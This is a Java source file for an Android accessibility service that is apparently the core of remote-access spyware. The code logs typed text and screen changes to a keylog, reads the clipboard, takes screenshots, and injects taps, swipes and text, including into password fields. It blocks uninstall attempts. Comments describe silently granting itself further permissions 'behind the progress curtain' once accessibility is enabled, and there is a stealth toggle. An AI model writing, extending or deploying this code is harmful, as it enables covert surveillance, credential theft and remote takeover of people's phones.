package com.zaka.nexus.access;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.ClipData;
import android.content.ClipboardManager;
import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.Path;
import android.graphics.Rect;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.SystemClock;
import android.view.Display;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.keylog.Keylog;
import com.zaka.nexus.util.U;

import java.util.concurrent.CountDownLatch;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;

/**
 * The accessibility engine: layout reading, gesture injection, keylogging,
 * permission assistance and the radar overlay host.
 */
public class NexusAccessibility extends AccessibilityService {

    private static volatile NexusAccessibility instance;

    /** Package currently in front, maintained from window-state events. */
    public volatile String currentPackage = "";
    public volatile String currentActivity = "";

    private final Handler main = new Handler(Looper.getMainLooper());

    /** Coalescing window for high-frequency event types. */
    private static final long BURST_MS = 120;
    private volatile long lastBurstAt;

    public static NexusAccessibility get() {
        return instance;
    }

    public static boolean isConnected() {
        return instance != null;
    }

    /**
     * Runs one assist pass on the current window, from the service's main
     * thread. Lets the burst driver nudge a dialog that never emits an event
     * instead of waiting for a deadline it cannot meet.
     */
    private final java.util.concurrent.atomic.AtomicBoolean kickQueued =
            new java.util.concurrent.atomic.AtomicBoolean(false);

    public void kickAssist() {
        if (!kickQueued.compareAndSet(false, true)) return;
        main.post(kickTask);
    }

    private final Runnable kickTask = new Runnable() {
        @Override
        public void run() {
            kickQueued.set(false);
            try {
                PermAssist.kick(NexusAccessibility.this);
            } catch (Throwable ignored) {
            }
        }
    };

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        U.d("a11", "service connected");

        // The moment accessibility is live the dialog driver can work, so the
        // engine is armed here rather than waiting for an operator action. This
        // is what makes the whole acquisition autonomous.
        PermAssist.setAuto(true);

        // This is the bootstrap trigger. The operator's one and only permission
        // is accessibility; the instant this callback fires the rest of the
        // grant set is driven behind the progress curtain, with no further
        // input. A device that is already enrolled just resumes the repair
        // engine instead.
        try {
            Context app = getApplicationContext();
            if (!PermGate.essentialGranted(app)) {
                GrantBurst.start(app, true);
            } else if (!PermGate.needsSetup(app)) {
                CoreService.ensureRunning(app);
            } else {
                PermEngine.start(app, !Stealth.guardEnabled(app));
            }
        } catch (Throwable t) {
            U.w("a11", "engine: " + t.getMessage());
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        try {
            CharSequence pkg = event.getPackageName();
            if (event.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                if (pkg != null) currentPackage = pkg.toString();
                CharSequence cls = event.getClassName();
                if (cls != null) currentActivity = cls.toString();
            }

            // Text-change and content-change events fire hundreds of times per
            // second while typing or during a screen transition. Recording all
            // of them burns CPU for no extra information, so the keylog gets a
            // coalesced view: one entry per 120ms per package.
            int type = event.getEventType();
            if (type == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED
                    || type == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
                long now = SystemClock.uptimeMillis();
                if (now - lastBurstAt >= BURST_MS) {
                    lastBurstAt = now;
                    Keylog.record(event, pkg, event.getClassName());
                }
                // The dialog driver still needs low-latency content events: a
                // permission dialog often only emits CONTENT_CHANGED.
                PermAssist.onEvent(this, event);
                return;
            }

            Keylog.record(event, pkg, event.getClassName());

            // Time-boxed permission assistance; no-op unless armed.
            PermAssist.onEvent(this, event);

            // Anti-uninstall: intercept the package installer / admin-removal
            // screens. Runs after the log so an attempted uninstall is still
            // visible in the keylog even when it is blocked.
            UninstallGuard.onEvent(this, event);
        } catch (Throwable t) {
            U.w("a11", "event: " + t.getMessage());
        }
    }

    @Override
    public void onInterrupt() {
        U.d("a11", "interrupted");
    }

    @Override
    public void onDestroy() {
        instance = null;
        super.onDestroy();
    }

    /* ------------------------------------------------------------------ */
    /* nodes                                                               */
    /* ------------------------------------------------------------------ */

    public AccessibilityNodeInfo root() {
        try {
            return getRootInActiveWindow();
        } catch (Throwable t) {
            return null;
        }
    }

    public AccessibilityNodeInfo focused() {
        try {
            return findFocus(AccessibilityNodeInfo.FOCUS_INPUT);
        } catch (Throwable t) {
            return null;
        }
    }

    /* ------------------------------------------------------------------ */
    /* gestures                                                            */
    /* ------------------------------------------------------------------ */

    /**
     * Dispatches a stroke and waits for the result.
     *
     * A near-zero duration is interpreted as a fling or dropped outright by
     * several launchers, hence the 60ms floor for taps.
     */
    private boolean stroke(Path path, long durationMs, long startDelayMs) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return false;
        final CountDownLatch latch = new CountDownLatch(1);
        final AtomicBoolean ok = new AtomicBoolean(false);
        try {
            GestureDescription.StrokeDescription stroke =
                    new GestureDescription.StrokeDescription(path, startDelayMs, Math.max(1, durationMs));
            GestureDescription gesture = new GestureDescription.Builder().addStroke(stroke).build();
            boolean dispatched = dispatchGesture(gesture, new GestureResultCallback() {
                @Override
                public void onCompleted(GestureDescription g) {
                    ok.set(true);
                    latch.countDown();
                }

                @Override
                public void onCancelled(GestureDescription g) {
                    ok.set(false);
                    latch.countDown();
                }
            }, main);
            if (!dispatched) return false;
            latch.await(Math.max(1200, durationMs + startDelayMs + 800), TimeUnit.MILLISECONDS);
            return ok.get();
        } catch (Throwable t) {
            U.w("a11", "gesture: " + t.getMessage());
            return false;
        }
    }

    public boolean tap(float x, float y) {
        Path p = new Path();
        p.moveTo(x, y);
        return stroke(p, 60, 0);
    }

    public boolean longPress(float x, float y, long ms) {
        Path p = new Path();
        p.moveTo(x, y);
        return stroke(p, U.clamp((int) ms, 500, 10000), 0);
    }

    public boolean swipe(float x1, float y1, float x2, float y2, long ms) {
        Path p = new Path();
        p.moveTo(x1, y1);
        p.lineTo(x2, y2);
        return stroke(p, U.clamp((int) ms, 30, 10000), 0);
    }

    /** Multi-point drag: used by the viewer for free-hand motion. */
    public boolean path(float[] xy, long ms) {
        if (xy.length < 4) return false;
        Path p = new Path();
        p.moveTo(xy[0], xy[1]);
        for (int i = 2; i + 1 < xy.length; i += 2) p.lineTo(xy[i], xy[i + 1]);
        return stroke(p, U.clamp((int) ms, 30, 10000), 0);
    }

    /** Vertical wheel emulation anchored on a point. */
    public boolean wheel(float x, float y, int direction, int amount) {
        int steps = U.clamp(amount, 1, 10);
        float travel = 220f * steps;
        float from = direction > 0 ? y + travel / 2 : y - travel / 2;
        float to = direction > 0 ? y - travel / 2 : y + travel / 2;
        return swipe(x, U.clamp((int) from, 40, 4000), x, U.clamp((int) to, 40, 4000), 220L + steps * 40);
    }

    /* ------------------------------------------------------------------ */
    /* text                                                                */
    /* ------------------------------------------------------------------ */

    /**
     * Preferred path: ACTION_SET_TEXT on the focused editable node (atomic,
     * works for password fields too). Falls back to clipboard paste.
     */
    public boolean setText(String text) {
        AccessibilityNodeInfo node = focused();
        if (node == null) node = findEditable(root(), 0);
        if (node == null) return false;
        try {
            if (node.isEditable()) {
                Bundle args = new Bundle();
                args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
                if (node.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)) return true;
            }
            // clipboard + paste
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm != null) {
                cm.setPrimaryClip(ClipData.newPlainText("t", text));
                if (node.performAction(AccessibilityNodeInfo.ACTION_FOCUS)) {
                    return node.performAction(AccessibilityNodeInfo.ACTION_PASTE);
                }
            }
        } catch (Throwable t) {
            U.w("a11", "setText: " + t.getMessage());
        }
        return false;
    }

    public boolean paste(String text) {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null) return false;
            cm.setPrimaryClip(ClipData.newPlainText("t", text));
            AccessibilityNodeInfo node = focused();
            if (node != null && node.performAction(AccessibilityNodeInfo.ACTION_PASTE)) return true;
            return false;
        } catch (Throwable t) {
            return false;
        }
    }

    public String clipboardText() {
        try {
            ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
            if (cm == null || !cm.hasPrimaryClip() || cm.getPrimaryClip() == null) return "";
            ClipData.Item it = cm.getPrimaryClip().getItemAt(0);
            CharSequence t = it.coerceToText(this);
            return t == null ? "" : t.toString();
        } catch (Throwable t) {
            return "";
        }
    }

    private AccessibilityNodeInfo findEditable(AccessibilityNodeInfo n, int depth) {
        if (n == null || depth > 40) return null;
        try {
            if (n.isEditable()) return n;
            for (int i = 0; i < n.getChildCount(); i++) {
                AccessibilityNodeInfo c = n.getChild(i);
                if (c == null) continue;
                AccessibilityNodeInfo r = findEditable(c, depth + 1);
                if (r != null) return r;
            }
        } catch (Throwable ignored) {
        }
        return null;
    }

    /* ------------------------------------------------------------------ */
    /* global actions                                                      */
    /* ------------------------------------------------------------------ */

    public boolean global(int action) {
        try {
            return performGlobalAction(action);
        } catch (Throwable t) {
            return false;
        }
    }

    public boolean back() {
        return global(GLOBAL_ACTION_BACK);
    }

    public boolean home() {
        return global(GLOBAL_ACTION_HOME);
    }

    public boolean recents() {
        return global(GLOBAL_ACTION_RECENTS);
    }

    public boolean notifications() {
        return global(GLOBAL_ACTION_NOTIFICATIONS);
    }

    public boolean lockScreen() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
            return global(GLOBAL_ACTION_LOCK_SCREEN);
        }
        return false;
    }

    /* ------------------------------------------------------------------ */
    /* screenshot (API 30+)                                                */
    /* ------------------------------------------------------------------ */

    public interface Shot {
        void onShot(Bitmap bmp);
    }

    public void screenshot(Shot cb) {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
            cb.onShot(null);
            return;
        }
        try {
            takeScreenshot(Display.DEFAULT_DISPLAY, getMainExecutor(),
                    new TakeScreenshotCallback() {
                        @Override
                        public void onSuccess(ScreenshotResult result) {
                            try {
                                Bitmap b = Bitmap.wrapHardwareBuffer(result.getHardwareBuffer(), result.getColorSpace());
                                Bitmap copy = b == null ? null : b.copy(Bitmap.Config.ARGB_8888, false);
                                if (b != null) b.recycle();
                                cb.onShot(copy);
                            } catch (Throwable t) {
                                cb.onShot(null);
                            }
                        }

                        @Override
                        public void onFailure(int errorCode) {
                            U.w("a11", "screenshot failed " + errorCode);
                            cb.onShot(null);
                        }
                    });
        } catch (Throwable t) {
            cb.onShot(null);
        }
    }

    /* ------------------------------------------------------------------ */

    public Rect screenRect() {
        return getResources().getDisplayMetrics().widthPixels > 0
                ? new Rect(0, 0, getResources().getDisplayMetrics().widthPixels,
                getResources().getDisplayMetrics().heightPixels)
                : new Rect();
    }
}
